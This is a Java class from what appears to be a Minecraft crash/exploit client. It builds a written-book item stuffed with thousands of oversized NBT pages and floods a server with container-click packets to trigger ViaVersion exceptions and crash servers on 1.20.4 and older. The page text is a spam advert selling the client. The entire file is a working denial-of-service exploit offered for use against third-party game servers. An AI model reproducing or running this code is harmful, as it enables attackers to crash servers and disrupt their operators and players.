package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtElement;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import us.whitedev.crashers.Crasher;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataWrittenBookContent;
import us.whitedev.protocol.components.data.impl.Filterable;
import us.whitedev.protocol.components.objects.ItemStack;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

public class Spectre3 implements Crasher {
    private static final String METHOD_NAME = "Spectre3";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int pagesAmount = Integer.parseInt(args[3]);
        int size = Integer.parseInt(args[4]);
        String type = args[5].toLowerCase(Locale.ROOT);
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
            Filterable<NbtElement> page = getPageContent(size, type);
            List<Filterable<NbtElement>> pages = new ArrayList<>(pagesAmount);
            for (int i = 0; i < pagesAmount; ++i) pages.add(page);

            DataWrittenBookContent bookContent = new DataWrittenBookContent(
                    new Filterable<>("Xynis", null),
                    mc.player.getName().getString(),
                    1, pages, true);

            DataComponents components = new DataComponents();
            components.put(bookContent);
            ItemStack item = new ItemStack(1133, 1, components);

            PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10,
                    PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK,
                    item, new Int2ObjectArrayMap<>()), packets);
        } else {
            msgHelper.sendMessage("To use " + getName() + " you must be using &cVersion 1.20.5/1.21.4&7, and your current protocol is &c" + protocol, true);
        }

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private Filterable<NbtElement> getPageContent(int size, String mode) {
        return switch (mode) {
            case "convert" -> {
                NbtCompound pageNbtBuilder = new NbtCompound();
                for (int i = 0; i < size; ++i) pageNbtBuilder.putString(String.valueOf(i), getXynisLabel());
                yield new Filterable<>(pageNbtBuilder, null);
            }
            default -> {
                NbtList listTag = new NbtList();
                for (int i = 0; i < size; ++i) listTag.add(i, NbtString.of(getXynisLabel()));
                yield new Filterable<>(listTag, null);
            }
        };
    }

    private String getXynisLabel() {
        return """
                        \s
                        \s
                        BUY SOURCE OF XYNISCLIENT ON OUR DISCORD!
                        BEST EXCLUSIVE CRASH/EXPLOIT CLIENT
                        
                        -> JOIN HERE: discord.gg/3jqFtrNnjc <-
                        -> SUBSCRIBE TODAY: youtube.com/@xynis <-
                        \s
                        \s
                        """;
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[1], pages[6000], size[1], type[Convert]"; }
    @Override public String getDescription() { return "ViaVersion Exceptions Crasher (1.20.4- Servers)"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Pages", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Type", OptionType.LIST, new String[]{"Convert","Illegal"})
        );
    }
}
